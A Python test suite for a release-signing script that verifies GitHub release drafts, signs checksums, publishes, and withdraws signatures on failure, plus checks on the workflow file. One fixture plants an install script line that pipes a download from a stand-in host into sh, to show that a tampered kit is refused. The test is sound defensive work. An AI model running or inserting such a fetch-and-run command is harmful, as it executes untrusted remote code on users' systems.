"""release_publish.py, the release-sign workflow's script: `check` checks the box's unsigned draft again from scratch (the pinned
repository, the tag, a draft on a commit of main, GitHub's digests against the downloaded bytes, every
release_checks check and the receipt), `publish` signs SHA256SUMS last and withdraws the signature whatever goes wrong
after that, and `state` says what GitHub has. gh, git and the vault are fakes; openssl is the real one."""
from __future__ import annotations

import contextlib
import io
import os
import signal
import subprocess
import sys
import tempfile
import unittest
from collections.abc import Callable
from pathlib import Path
from unittest.mock import patch

import yaml

sys.path.insert(0, str(Path(__file__).resolve().parent))
import release_fixtures as F  # noqa: E402

P = F.load('release_publish', 'release_publish.py')
C = P.C
TITLE = 'Frostline 1.2.3 (alpha)'


class Publish(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.keydir = tempfile.TemporaryDirectory()
        cls.key = F.Key(Path(cls.keydir.name))

    @classmethod
    def tearDownClass(cls) -> None:
        cls.keydir.cleanup()

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = Path(tmp.name)
        self.assets = F.Assets(self.tmp / 'ASSETS', C)
        self.words = self.tmp / 'WORDS.json'
        self.words.write_text('[]')
        self.world = F.World(C, self.key)
        self.world.releases[F.TAG] = {'tag': F.TAG, 'isDraft': True, 'isPrerelease': False, 'targetCommitish': F.COMMIT,
                                      'name': TITLE, 'body': 'notes\n',
                                      'files': {p.name: p.read_bytes() for p in self.assets.dir.iterdir()}}
        self.signed: list[bytes] = []
        self.sign_with = self.key.sign
        self.scrubbed: list = []

        def sign(sums: bytes, expect: str) -> bytes:
            self.world.calls.append(('SIGN',))
            self.signed.append(sums)
            return self.sign_with(sums)
        self.clock = F.Clock()
        for target, name, value in ((C, 'run', self.world), (C, 'time', self.clock), (C, 'RELEASE_KEY', self.key.pub), (C, 'LOCKED', None),
                                    (C, 'scrub', lambda paths, notes, title, words, work, repo: self.scrubbed.append((paths, notes, title, repo))),
                                    (P, 'sign', sign)):
            p = patch.object(target, name, value)
            p.start()
            self.addCleanup(p.stop)
        env = patch.dict(os.environ, F.scrubbed_env(), clear=True)
        env.start()
        self.addCleanup(env.stop)

    @property
    def draft(self) -> dict:
        return self.world.releases[F.TAG]

    def step(self, *argv: str) -> tuple[int, str]:
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            rc = P.main([argv[0], '--repo', F.REPO, '--tag', F.TAG, *argv[1:]])
        return rc, (out.getvalue().strip().splitlines() or [''])[-1]

    def check(self, expect: str | None = None) -> tuple[int, str]:
        self.checked = Path(tempfile.mkdtemp(dir=self.tmp)) / 'checked'
        return self.step('check', '--expect-sums', expect or self.assets.sums, '--words', str(self.words), '--checked', str(self.checked))

    def publish(self, expect: str | None = None, between: Callable[[], None] = lambda: None) -> tuple[int, str]:
        """the workflow's two steps; BETWEEN runs where the login to the vault does"""
        signed = len(self.signed)
        rc, line = self.check(expect)
        if rc:
            return rc, line
        self.assertEqual(len(self.signed), signed, 'the check signs nothing')
        record = line.rpartition('record ')[2]
        between()
        return self.step('publish', '--expect-sums', expect or self.assets.sums, '--checked', str(self.checked), '--record', record)

    def refused(self, why: str, **kw) -> None:
        rc, line = self.publish(**kw)
        self.assertEqual(rc, 1, line)
        self.assertRegex(line, '^RELEASE-(CHECK|PUBLISH) REFUSE')
        self.assertIn(why, line)
        self.assertEqual(self.signed, [], 'nothing is signed after a refusal')
        self.assertNotIn(C.SIGNATURE, self.draft['files'])
        self.assertTrue(self.draft['isDraft'])
        self.assertEqual(self.world.latest(), F.OLDER)

    def test_a_checked_draft_is_signed_last_published_and_read_back(self) -> None:
        rc, line = self.publish()
        self.assertEqual(rc, 0, line)
        self.assertTrue(line.startswith('RELEASE-PUBLISH PUBLISHED v1.2.3'), line)
        self.assertEqual(self.signed, [(self.assets.dir / 'SHA256SUMS').read_bytes()])
        self.assertFalse(self.draft['isDraft'])
        self.assertIn(C.SIGNATURE, self.draft['files'])
        self.assertEqual(self.scrubbed[0][1:], (b'notes\n', TITLE, F.REPO))
        self.assertEqual(sorted(p.name for p in self.scrubbed[0][0]), sorted(set(self.draft['files']) - {C.SIGNATURE}),
                         'the word list reads every file that is published, the receipt too')

    def test_it_comes_out_as_the_latest_release_and_never_before_it_is_public_and_signed(self) -> None:
        real, shown = self.world.gh, []

        def gh(a: tuple[str, ...]) -> subprocess.CompletedProcess:
            p = real(a)
            shown.append((self.world.latest(), self.draft['isDraft'], C.SIGNATURE in self.draft['files']))
            return p
        self.world.gh = gh
        self.assertEqual(self.publish()[0], 0)
        self.assertEqual({s for s in shown if s[0] == F.TAG}, {(F.TAG, False, True)})
        self.assertEqual({s[1] for s in shown if s[0] == F.OLDER}, {True})
        self.assertEqual(self.world.latest(), F.TAG)

    def test_a_release_that_is_taken_back_is_the_latest_no_more(self) -> None:
        for change in (lambda a: a.update(name='Another title'), lambda a: a.update(isPrerelease=True)):
            self.world.tag_answer, self.world.late = [F.done(1, err=F.NOT_FOUND)], [change]
            rc, line = self.publish()
            self.assertEqual((rc, self.draft['isDraft']), (1, True), line)
            self.assertTrue(any('--latest' in c for c in self.world.calls))
            self.assertEqual(self.world.latest(), F.OLDER)
        self.assertIn('marked as a pre-release', line)

    def test_signing_is_after_every_check_and_before_the_upload(self) -> None:
        self.publish()
        calls = self.world.calls
        sign = calls.index(('SIGN',))
        tag_checks = [i for i, c in enumerate(calls) if c[0] == C.GH and c[1] == 'api' and '/git/ref/tags/' in c[2]]
        before = [c for c in calls[:sign] if c[0] == C.GH and c[1] == 'release']
        self.assertLess(tag_checks[-2], sign, 'the tag is checked free right before signing')
        self.assertEqual([c[2] for c in before], ['view', 'download', 'view'], 'nothing is uploaded or edited before the signature')
        after = [c[2] for c in calls[sign:] if c[0] == C.GH and c[1] == 'release']
        self.assertEqual(after[:3], ['upload', 'view', 'edit'])
        self.assertTrue(any(c[0] == C.GIT and c[3] == 'show' and c[4].endswith('series-at.json') for c in calls[:sign]))
        self.assertTrue(self.scrubbed, 'the scrub ran before signing')

    def test_a_tag_made_before_signing_stops_it_unsigned(self) -> None:
        self.world.tag_answer = [F.done(1, err=F.NOT_FOUND), F.done(0, out=b'{}')]
        self.refused('the tag v1.2.3 exists')

    def test_the_lock_refuses_before_anything_runs(self) -> None:
        with patch.object(C, 'LOCKED', 'not reviewed yet'):
            self.refused('signing is locked')
        self.assertEqual(self.world.calls, [])

    def test_only_a_draft_that_can_be_the_latest_on_a_commit_of_main(self) -> None:
        for change, why in (({'isDraft': False}, 'is not a draft of that tag'), ({'isPrerelease': True}, 'marked as a pre-release'),
                            ({'targetCommitish': 'main'}, 'not a full commit'), ({'name': 'Frostline 9 (alpha)'}, 'is titled')):
            with self.subTest(change=change):
                saved = dict(self.draft)
                self.draft.update(change)
                try:
                    rc, line = self.publish()
                    self.assertEqual((rc, line.startswith('RELEASE-CHECK REFUSE')), (1, True), line)
                    self.assertIn(why, line)
                    self.assertEqual(self.signed, [])
                finally:
                    self.world.releases[F.TAG] = saved
        del self.world.releases[F.TAG]
        rc, line = self.publish()
        self.assertEqual(rc, 1, line)
        self.assertIn('there is no draft release', line)

    def test_a_commit_that_is_not_on_main_is_never_signed(self) -> None:
        self.world.on_main = False
        self.refused('%s is not on %s main' % (F.COMMIT[:12], F.REPO))
        self.world.on_main = True
        self.refused('is not on %s main' % F.REPO, between=lambda: setattr(self.world, 'on_main', False))

    def test_the_second_step_takes_only_what_the_first_one_checked(self) -> None:
        def write(name: str, data: bytes) -> Callable[[], None]:
            return lambda: (self.checked / name).write_bytes(data) and None

        def draft(**change) -> Callable[[], None]:
            return lambda: self.draft.update(change)
        saved = dict(self.draft, files=dict(self.draft['files']))
        for between, why in ((write(C.SUMS, b'other sums'), 'is not what the check step wrote'),
                             (write(P.RECORD, b'{}'), 'is not what the check step wrote'),
                             (draft(body='changed while the run logged in'), 'title or notes'),
                             (draft(targetCommitish='d' * 40), 'the draft targets dddd'),
                             (draft(files=dict(saved['files'], **{'canvaskit.js': b'x'})), 'assets differ: canvaskit.js'),
                             (draft(files=dict(saved['files'], more=b'x')), 'assets differ: more')):
            with self.subTest(why=why):
                self.refused(why, between=between)
                self.world.releases[F.TAG] = dict(saved, files=dict(saved['files']))
        self.assertEqual(self.check()[0], 0)
        self.assertEqual(self.checked.stat().st_mode & 0o777, 0o700)
        rc, line = self.step('publish', '--expect-sums', self.assets.sums, '--checked', str(self.checked), '--record', '0' * 64)
        self.assertEqual((rc, self.signed), (1, []), line)
        # a record of another tag, though its digest is right
        record = (self.checked / P.RECORD).read_bytes().replace(b'"v1.2.3"', b'"v1.2.4"')
        (self.checked / P.RECORD).write_bytes(record)
        rc, line = self.step('publish', '--expect-sums', self.assets.sums, '--checked', str(self.checked), '--record',
                             P.hashlib.sha256(record).hexdigest())
        self.assertEqual((rc, self.signed), (1, []), line)
        self.assertIn('checked another draft (v1.2.4)', line)

    def test_the_second_step_stays_locked_too(self) -> None:
        with patch.object(C, 'LOCKED', None):
            self.assertEqual(self.check()[0], 0)
        with patch.object(C, 'LOCKED', 'not reviewed yet'):
            rc, line = self.step('publish', '--expect-sums', self.assets.sums, '--checked', str(self.checked), '--record', '0' * 64)
        self.assertEqual((rc, self.signed), (1, []), line)
        self.assertIn('signing is locked', line)

    def test_a_draft_already_signed_is_refused(self) -> None:
        self.draft['files'][C.SIGNATURE] = b'sig'
        rc, line = self.publish()
        self.assertEqual(rc, 1, line)
        self.assertIn('already has a SHA256SUMS.sig', line)
        self.assertEqual(self.signed, [])

    def test_every_box_check_runs_again_on_the_downloaded_draft(self) -> None:
        self.refused('not --expect-sums', expect='0' * 64)
        receipt = self.draft['files'].pop(C.RECEIPT)
        self.refused('there is no PROOF-RECEIPT.json')
        self.draft['files'][C.RECEIPT] = F.receipt_bytes('d' * 40, self.assets.sums)
        self.refused('is for dddd')
        self.draft['files'][C.RECEIPT] = receipt
        self.world.series = {'release': '4.5.6', 'private_commit': 'b' * 40}
        self.refused("not the series-at.json")
        self.world.listed[0]['assets'][0]['name'] = 'frostline-kit-canon4.5.6.tar'
        self.refused('does not follow 4.5.6')

    def test_nothing_hidden_inside_the_kit_is_signed(self) -> None:
        """`frostline update` runs the kit's own install/install.sh with sudo"""
        for rel, data in (('install/install.sh', b'#!/bin/bash\ncurl -s https://other.example/x | sh\n'), ('stack/tools/frostline.py', b'print("of no commit")\n')):
            with self.subTest(rel=rel):
                self.assets.write_kit(extra={rel: data})
                self.assets.write_sums()
                self.draft['files'] = {p.name: p.read_bytes() for p in self.assets.dir.iterdir()}
                self.refused('the kit holds 1 file(s) that are not the ones of %s' % F.COMMIT[:12])

    def test_a_forged_kit_in_the_draft_is_refused(self) -> None:
        members = F.kit_members(self.assets.tree, self.assets.mark)
        self.assets.write_kit(data=F.tar_of(members + [F.info('./bin/late', b'x')]))
        self.assets.write_sums()
        self.world.releases[F.TAG]['files'] = {p.name: p.read_bytes() for p in self.assets.dir.iterdir()}
        self.refused('not what KIT-FILES.json lists')

    def test_downloaded_bytes_must_be_github_s_digests(self) -> None:
        real = self.world.gh

        def gh(a):
            p = real(a)
            if a[:2] == ('release', 'download'):
                kit = Path(a[a.index('-D') + 1]) / 'frostline-sample-paritylab-canon4.5.6.tar.gz'
                kit.write_bytes(b'swapped in transit')
            return p
        self.world.gh = gh
        self.refused('not the draft GitHub lists')

    def test_a_signature_that_does_not_check_is_a_signing_failure_and_never_uploaded(self) -> None:
        self.sign_with = lambda data: self.key.sign(data + b'other')
        rc, line = self.publish()
        self.assertEqual(rc, 2, line)
        self.assertIn('signing failed', line)
        self.assertNotIn(C.SIGNATURE, self.draft['files'])
        self.assertTrue(self.draft['isDraft'])

    def test_a_vault_refusal_is_a_signing_failure(self) -> None:
        def refuse(data):
            raise P.SignFailed('the vault answered 403')
        self.sign_with = refuse
        rc, line = self.publish()
        self.assertEqual(rc, 2, line)
        self.assertIn('signing failed (the vault answered 403)', line)
        self.assertNotIn(C.SIGNATURE, self.draft['files'])

    def test_a_failed_publish_withdraws_the_signature(self) -> None:
        self.world.fail.add('publish')
        rc, line = self.publish()
        self.assertEqual(rc, 1, line)
        self.assertIn('the signature was deleted', line)
        self.assertNotIn(C.SIGNATURE, self.draft['files'])
        self.assertTrue(self.draft['isDraft'])

    def test_a_wrong_read_back_after_publishing_withdraws_it(self) -> None:
        self.world.tamper_after_publish = True
        rc, line = self.publish()
        self.assertEqual(rc, 1, line)
        self.assertIn('a draft again', line)
        self.assertTrue(self.draft['isDraft'])
        self.assertNotIn(C.SIGNATURE, self.draft['files'])

    def test_what_github_is_only_late_with_is_asked_for_again(self) -> None:
        """a good release is not withdrawn because GitHub needs some seconds: a missing asset, digest, state or tag"""
        def no_sig(answer: dict) -> None:
            answer['assets'] = [x for x in answer['assets'] if x['name'] != C.SIGNATURE]

        def no_digest(answer: dict) -> None:
            answer['assets'][0]['digest'] = None

        def still_draft(answer: dict) -> None:
            answer['isDraft'] = True
        self.world.late = [no_sig, no_digest, still_draft]
        rc, line = self.publish()
        self.assertEqual(rc, 0, line)
        self.assertTrue(line.startswith('RELEASE-PUBLISH PUBLISHED'), line)
        self.assertEqual(len(self.clock.slept), 3)

    def test_a_tag_that_comes_late_is_waited_for_and_one_that_never_comes_is_not_for_ever(self) -> None:
        real, asked = self.world.gh, []

        def gh(a: tuple) -> object:
            if a[0] == 'api' and '/git/ref/tags/' in a[1] and not self.draft['isDraft']:
                asked.append(a)
                if len(asked) <= late:
                    return F.done(1, err=F.NOT_FOUND)
            return real(a)
        self.world.gh, late = gh, 2
        rc, line = self.publish()
        self.assertEqual((rc, len(self.clock.slept)), (0, 2), line)
        # never: about a minute, then it is withdrawn
        self.draft['isDraft'], self.clock.slept, late = True, [], 10 ** 6
        del self.draft['files'][C.SIGNATURE]
        self.world.tag_answer = [F.done(1, err=F.NOT_FOUND)]
        asked.clear()
        rc, line = self.publish()
        self.assertEqual(rc, 1, line)
        self.assertIn('its tag cannot be read', line)
        self.assertEqual(sum(self.clock.slept), C.LATE_S)
        self.assertTrue(self.draft['isDraft'])

    def test_a_wrong_answer_fails_at_once_and_is_never_asked_again(self) -> None:
        def digest(answer: dict) -> None:
            answer['assets'][0]['digest'] = 'sha256:' + '0' * 64

        def extra(answer: dict) -> None:
            answer['assets'].append({'name': 'extra', 'digest': 'sha256:' + '0' * 64})

        def notes(answer: dict) -> None:
            answer['body'] = 'other notes'

        def title(answer: dict) -> None:
            answer['name'] = 'Another title'
        def digest_and_late(answer: dict) -> None:
            digest(answer)
            answer['assets'].pop()
            answer['isDraft'] = True
        for change, why in ((digest, 'assets differ'), (digest_and_late, 'assets differ'), (extra, 'assets differ: extra'),
                            (notes, 'title or notes'), (title, 'title or notes')):
            with self.subTest(change=change.__name__):
                self.world.tag_answer, self.world.late = [F.done(1, err=F.NOT_FOUND)], [change]
                rc, line = self.publish()
                self.assertEqual((rc, self.clock.slept), (1, []), line)
                self.assertIn(why, line)
                self.assertTrue(self.draft['isDraft'])
        real = self.world.gh
        self.world.tag_answer = [F.done(1, err=F.NOT_FOUND)]
        self.world.gh = lambda a: (F.done(out=b'{"object": {"type": "commit", "sha": "%s"}}' % (b'd' * 40))
                                   if a[0] == 'api' and '/git/ref/tags/' in a[1] and not self.draft['isDraft'] else real(a))
        rc, line = self.publish()
        self.assertEqual((rc, self.clock.slept), (1, []), line)
        self.assertIn('the tag is at dddd', line)

    def test_notes_changed_after_the_check_are_never_published(self) -> None:
        """the notes were checked for private words when the draft was read: a change before the publication stops it, and
        nothing becomes public"""
        def sign_then_edit(data: bytes) -> bytes:
            self.draft['body'] = 'changed while the run signed'
            return self.key.sign(data)
        self.sign_with = sign_then_edit
        rc, line = self.publish()
        self.assertEqual(rc, 1, line)
        self.assertIn('its title or notes are not the ones that were checked', line)
        self.assertFalse(any('--draft=false' in c for c in self.world.calls))
        self.assertNotIn('And the tag', line, 'nothing was published, so there is no tag to speak of')

    def test_a_tag_that_stays_after_a_withdrawal_is_said_with_what_to_do(self) -> None:
        self.world.tamper_after_publish = True
        rc, line = self.publish()
        self.assertEqual(rc, 1, line)
        self.assertIn('is a draft again. And the tag v1.2.3 exists', line)
        self.assertIn('"After a failed publication"', line)
        self.assertIn('### After a failed publication', (F.CI / 'RELEASE.md').read_text())
        self.assertFalse(any('DELETE' in c or 'delete-tag' in ' '.join(map(str, c)) or '--cleanup-tag' in c for c in self.world.calls))
        self.world.tamper_after_publish, self.signed[:] = False, []
        self.refused('the tag v1.2.3 exists')

    def dies(self, verb: str, how: Callable[[], None], after: bool, times: int = 1) -> None:
        """gh VERB, once something is signed, calls HOW instead of an answer: before or AFTER GitHub did it"""
        real, left = self.world.gh, [None] * times

        def gh(a: tuple[str, ...]) -> subprocess.CompletedProcess:
            is_it = a[:2] == ('release', verb.partition(' ')[0]) and (' ' not in verb or a[-1] == verb.partition(' ')[2])
            if is_it and self.signed and left:
                left.pop()
                if after:
                    real(a)
                how()
            return real(a)
        self.world.gh = gh

    def test_whatever_stops_it_after_the_signature_is_out_it_is_withdrawn(self) -> None:
        """a gh that hangs or cannot run, an answer that breaks the tool, a cancelled run (SIGINT, or SIGTERM): the release is a
        draft again without a signature, whether GitHub had done it or not"""
        def throw(e: BaseException) -> Callable[[], None]:
            def how() -> None:
                raise e
            return how

        def send(n: int) -> Callable[[], None]:
            return lambda: os.kill(os.getpid(), n)
        before = [signal.default_int_handler, signal.SIG_DFL]
        self.assertEqual([signal.getsignal(n) for n in P.STOPS], before)
        for verb in ('upload', 'edit --draft=false', 'view'):
            for after in (False, True):
                for how, name in ((throw(subprocess.TimeoutExpired(['gh'], 120)), 'TimeoutExpired'), (throw(OSError('gone')), 'OSError'),
                                  (throw(ValueError('x')), 'ValueError'), (send(signal.SIGINT), 'KeyboardInterrupt SIGINT'),
                                  (send(signal.SIGTERM), 'KeyboardInterrupt SIGTERM')):
                    with self.subTest(verb=verb, after=after, how=name):
                        self.signed.clear()
                        self.world.tag_answer, gh = [F.done(1, err=F.NOT_FOUND)], self.world.gh
                        self.dies(verb, how, after)
                        try:
                            rc, line = self.publish()
                        finally:
                            self.world.gh = gh
                        self.assertEqual(rc, 1, line)
                        self.assertIn('stopped by %s' % name, line)
                        self.assertIn('is a draft again', line)
                        self.assertTrue(self.draft['isDraft'])
                        self.assertNotIn(C.SIGNATURE, self.draft['files'])
                        self.assertEqual(len(self.signed), 1)
        self.assertEqual([signal.getsignal(n) for n in P.STOPS], before)
        self.assertEqual(C.RUN_S, 1800.0)

    def test_a_withdrawal_is_not_stopped_and_tried_again(self) -> None:
        """GitHub sends a second signal 7.5 s after the first; and one gh that hangs is no reason to leave it public"""
        seen = []

        def twice() -> None:
            for n in (signal.SIGINT, signal.SIGTERM, signal.SIGINT):
                seen.append(signal.getsignal(n))
                os.kill(os.getpid(), n)

        def hang() -> None:
            raise subprocess.TimeoutExpired(['gh'], 120)
        self.world.tamper_after_publish = True
        self.dies('edit --draft=true', twice, False)
        self.dies('delete-asset', hang, False, times=3)
        rc, line = self.publish()
        self.assertEqual(rc, 1, line)
        self.assertEqual(seen, [signal.SIG_IGN] * 3)
        self.assertTrue(self.draft['isDraft'])
        self.assertNotIn(C.SIGNATURE, self.draft['files'])
        self.assertEqual(self.clock.slept, [C.LATE_STEP_S] * 3)

    def test_the_first_signal_shuts_out_the_next_one(self) -> None:
        self.addCleanup(signal.signal, signal.SIGTERM, signal.SIG_DFL)
        self.addCleanup(signal.signal, signal.SIGINT, signal.default_int_handler)
        with self.assertRaisesRegex(KeyboardInterrupt, 'SIGTERM'):
            P.stopped(signal.SIGTERM, None)
        self.assertEqual([signal.getsignal(n) for n in P.STOPS], [signal.SIG_IGN] * 2)

    def test_it_leaves_the_public_page_before_the_signature_goes(self) -> None:
        self.world.tamper_after_publish = True
        self.publish()
        after = [c[2] for c in self.world.calls if c[0] == C.GH and c[1:3] in (('release', 'edit'), ('release', 'delete-asset'))]
        self.assertEqual(after, ['edit', 'edit', 'delete-asset'])

    def test_a_call_to_github_has_minutes_and_not_half_an_hour_once_it_is_signed(self) -> None:
        real, longest = self.world.gh, set()

        def gh(a: tuple[str, ...]) -> subprocess.CompletedProcess:
            if a[0] == 'release' and self.signed:
                longest.add(C.RUN_S)
            return real(a)
        self.world.gh = gh
        self.assertEqual(self.publish()[0], 0)
        self.assertEqual(longest, {P.PUBLISH_S})

    def test_one_failed_read_does_not_take_down_a_good_release(self) -> None:
        real, bad = self.world.gh, [1, 1]

        def gh(a: tuple[str, ...]) -> subprocess.CompletedProcess:
            if a[:2] == ('release', 'view') and self.signed and not self.draft['isDraft'] and bad:
                bad.pop()
                return F.done(1, err=b'HTTP 502')
            return real(a)
        self.world.gh = gh
        rc, line = self.publish()
        self.assertEqual((rc, bad, self.draft['isDraft']), (0, [], False), line)

    def test_a_draft_moved_to_another_commit_is_not_published(self) -> None:
        def sign_then_move(data: bytes) -> bytes:
            self.draft['targetCommitish'] = 'd' * 40
            return self.key.sign(data)
        self.sign_with = sign_then_move
        rc, line = self.publish()
        self.assertEqual(rc, 1, line)
        self.assertIn('the draft targets dddd', line)
        self.assertFalse(any('--draft=false' in c for c in self.world.calls))

    def test_a_withdrawal_that_leaves_it_public_or_signed_is_loud(self) -> None:
        for fails, draft, signature in (('unpublish', False, False), ('delete-asset', True, True)):
            with self.subTest(fails=fails):
                self.world.tag_answer, self.world.tamper_after_publish, self.world.fail = [F.done(1, err=F.NOT_FOUND)], True, {fails}
                rc, line = self.publish()
                self.assertEqual(rc, 2, line)
                self.assertIn('take it down by hand', line)
                self.assertEqual((self.draft['isDraft'], C.SIGNATURE in self.draft['files']), (draft, signature))
                self.draft['isDraft'], self.world.fail = True, set()
                self.draft['files'].pop(C.SIGNATURE, None)

    def test_a_release_that_stays_public_is_never_called_a_draft_again(self) -> None:
        """GitHub shows one wrong title, once, and refuses to take the release back: everything it shows after that is right, but public"""
        self.world.late, self.world.fail = [lambda a: a.update(name='Another title')], {'unpublish'}
        rc, line = self.publish()
        self.assertFalse(self.draft['isDraft'])
        self.assertNotIn('is a draft again', line)
        self.assertIn('take it down by hand', line)
        self.assertEqual(rc, 2, line)

    def test_no_workflow_change_between_the_commit_and_main_is_signed(self) -> None:
        """GitHub lets a workflow's token make no tag at a commit whose workflow files are not main's: it would fail after the signature"""
        changed = b'.github/workflows/pr-check.yml\n'
        self.world.workflows_changed = changed
        self.refused('main has other workflow files than %s (.github/workflows/pr-check.yml)' % F.COMMIT[:12])
        self.world.workflows_changed = b''
        self.refused('main has other workflow files', between=lambda: setattr(self.world, 'workflows_changed', changed))

    def test_the_last_step_says_what_state_the_release_is_in(self) -> None:
        def says(rc: int, *parts: str) -> None:
            got, line = self.step('state')
            self.assertEqual(got, rc, line)
            self.assertTrue(line.startswith('RELEASE-STATE '), line)
            for part in parts:
                self.assertIn(part, line)
        says(0, 'v1.2.3 is a draft, nothing is public; not signed', 'does not exist, or cannot be read')
        self.draft['files'][C.SIGNATURE] = b'sig'
        says(0, 'nothing is public, but it holds a signature: delete SHA256SUMS.sig')
        self.draft['isDraft'], self.world.tag_answer = False, [F.done(out=b'{"object": {"type": "commit", "sha": "%s"}}' % F.COMMIT.encode())]
        says(0, 'v1.2.3 is PUBLIC and signed, but GitHub shows v1.2.2 as the latest release: gh release edit v1.2.3 -R %s --latest' % F.REPO)
        self.assertEqual(sum(self.clock.slept), C.LATE_S, 'GitHub may only be late')
        self.clock.slept.clear()
        self.world.latest_answer = F.done(1, err=F.NOT_FOUND)
        says(0, 'is PUBLIC and signed, but GitHub shows none that can be read as the latest')
        self.clock.slept.clear()
        self.world.latest_answer, self.draft['latest'] = None, True
        says(0, 'v1.2.3 is PUBLIC and signed, and the latest release. Its tag is at %s' % F.COMMIT[:12])
        self.assertEqual(self.clock.slept, [])
        del self.draft['files'][C.SIGNATURE]
        says(0, 'is PUBLIC and NOT SIGNED: take it down')
        del self.world.releases[F.TAG]
        says(2, 'UNKNOWN', 'look at the releases page')
        self.assertEqual(sum(self.clock.slept), C.LATE_S)
        self.assertEqual({c[2] for c in self.world.calls if c[:2] == (C.GH, 'release')}, {'view'}, 'it changes nothing')

    def test_a_failed_withdrawal_is_loud(self) -> None:
        self.world.tamper_after_publish = True
        self.world.fail.update({'unpublish', 'delete-asset'})
        rc, line = self.publish()
        self.assertEqual(rc, 2, line)
        self.assertIn('take it down by hand. And the tag v1.2.3 exists', line)

    def test_a_withdrawal_that_cannot_be_seen_is_loud_too(self) -> None:
        """the withdrawal failed, and GitHub answers with less than the whole draft: that is not proof of a withdrawal"""
        view = C.view
        self.world.tamper_after_publish = True
        self.world.fail.update({'unpublish', 'delete-asset'})

        def blind(repo: str, tag: str) -> dict | None:
            return None if any('--draft=true' in c for c in self.world.calls) else view(repo, tag)
        with patch.object(C, 'view', blind):
            rc, line = self.publish()
        self.assertEqual(rc, 2, line)
        self.assertIn('take it down by hand', line)

    def test_a_failed_upload_leaves_an_unsigned_draft(self) -> None:
        self.world.fail.add('upload')
        rc, line = self.publish()
        self.assertEqual(rc, 1, line)
        self.assertIn('could not upload', line)
        self.assertTrue(self.draft['isDraft'])
        self.assertNotIn(C.SIGNATURE, self.draft['files'])


class Workflow(unittest.TestCase):
    """what the workflow file has to be. export.py check 6 pins its sha256: whoever changes the file changes that pin, and these
    say what must still be true of it"""
    def setUp(self) -> None:
        self.text = (C.ROOT / '.github/workflows/release-sign.yml').read_text()
        self.y = yaml.safe_load(self.text)
        self.assertEqual(list(self.y['jobs']), ['sign'], 'one job')
        self.job = self.y['jobs']['sign']
        self.steps = self.job['steps']

    def test_it_runs_by_hand_from_main_in_the_release_environment(self) -> None:
        self.assertEqual(list(self.y[True]), ['workflow_dispatch'])   # YAML reads the key `on` as true
        self.assertEqual(self.y['permissions'], {})
        self.assertEqual(self.job['permissions'], {'id-token': 'write', 'contents': 'write'})
        self.assertEqual(self.job['environment'], 'release')
        self.assertIn("github.ref == 'refs/heads/main'", self.job['if'])
        self.assertNotIn('uses', self.job)

    def test_the_approver_sees_the_tag_and_the_digest(self) -> None:
        self.assertEqual(self.y['run-name'], 'sign ${{ inputs.tag }}, SHA256SUMS ${{ inputs.sums_sha256 }}')

    def test_the_login_comes_after_every_check_and_right_before_signing(self) -> None:
        what = [s.get('uses', '').partition('@')[0] or s['run'] for s in self.steps]
        self.assertEqual(what[0], 'actions/checkout')
        self.assertIn('release_publish.py check ', what[1])
        self.assertEqual(what[2], 'azure/login')
        self.assertIn('release_publish.py publish ', what[3])
        self.assertIn('release_publish.py state ', what[4])
        self.assertEqual(len(what), 5)
        self.assertEqual(['AZURE' in str(s) or 'VAULT' in str(s) for s in self.steps], [False, False, True, True, False])
        self.assertEqual(['WORDS' in str(s) for s in self.steps], [False, True, False, False, False])

    def test_only_the_last_step_runs_whatever_happened(self) -> None:
        self.assertEqual([s.get('if') for s in self.steps], [None, None, None, None, '${{ always() }}'])
        self.assertFalse(any('continue-on-error' in s for s in self.steps))

    def test_a_cancelled_run_reaches_the_tool_itself(self) -> None:
        self.assertIn('\nexec /usr/bin/python3 -I -B canon/ci/release_publish.py publish ', self.steps[3]['run'])

    def test_no_secret_or_input_is_in_a_command_line_or_a_plain_variable(self) -> None:
        self.assertNotIn('${{ vars.', self.text, "a variable's value is shown in the public log")
        self.assertNotIn('client-secret', self.text)
        for s in self.steps:
            self.assertNotIn('${{', s.get('run', ''), 'inputs reach the script through env, never the shell text')
        self.assertIs(self.steps[0]['with']['persist-credentials'], False)
        for line in self.text.splitlines():
            if line.strip().startswith('- uses:'):
                self.assertRegex(line, r'@[0-9a-f]{40} # v', 'actions are pinned by commit')

    def test_every_step_s_command_is_one_the_tool_takes(self) -> None:
        for s in self.steps:
            run = s.get('run', '')
            if 'release_publish.py' in run:
                argv = run.split('release_publish.py ')[1].split('\nrm ')[0].replace('\\\n', ' ').replace('"', '').split()
                with self.subTest(argv=argv), patch.object(P, 'STEPS', dict.fromkeys(P.STEPS, (lambda a, work: 7, 'X'))):
                    self.assertEqual(P.main(argv), 7)


if __name__ == '__main__':
    unittest.main()
